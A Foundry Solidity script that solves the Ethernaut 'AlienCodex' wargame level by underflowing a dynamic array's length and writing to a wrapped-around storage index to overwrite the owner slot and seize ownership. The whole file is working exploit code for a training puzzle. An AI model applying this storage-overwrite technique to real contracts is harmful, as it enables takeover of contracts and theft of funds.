// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console2} from "forge-std/Script.sol";
import {IAlienCodex} from "../src/interfaces/IAlienCodex.sol";

contract AlienCodexScript is Script {
    function run() external {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address instance = vm.envAddress("INSTANCE_ADDRESS");
        address player = vm.addr(privateKey);

        IAlienCodex target = IAlienCodex(instance);

        address ownerBefore = target.owner();
        bool contactBefore = target.contact();

        console2.log("--- AlienCodex Exploit ---");
        console2.log("Target Instance:", instance);
        console2.log("Player Address :", player);
        console2.log("Owner Before   :", ownerBefore);
        console2.log("Contact Before :", contactBefore);

        if (ownerBefore == player) {
            console2.log("Player is already the owner! Submit instance in Ethernaut.");
            return;
        }

        // Dynamic array `codex` lives at Slot 1 -> elements start at keccak256(abi.encode(1))
        uint256 baseSlot = uint256(keccak256(abi.encode(uint256(1))));
        uint256 indexForSlot0 = (type(uint256).max - baseSlot) + 1;
        bytes32 ownerPayload = bytes32(uint256(uint160(player)));

        console2.log("baseSlot       :");
        console2.logBytes32(bytes32(baseSlot));
        console2.log("indexForSlot0  :");
        console2.logBytes32(bytes32(indexForSlot0));

        vm.startBroadcast(privateKey);

        // 1. Set contact = true if not already set
        if (!contactBefore) {
            target.makeContact();
        }

        // 2. Underflow codex.length (0 -> 2^256 - 1)
        target.retract();

        // 3. Overwrite Slot 0 (_owner) by wrapping around 2^256 storage space
        target.revise(indexForSlot0, ownerPayload);

        vm.stopBroadcast();

        address ownerAfter = target.owner();
        console2.log("Owner After    :", ownerAfter);

        require(ownerAfter == player, "Exploit failed: owner not transferred to player");
        console2.log(">>> SUCCESS! AlienCodex ownership claimed! Submit instance in Ethernaut. <<<");
    }
}
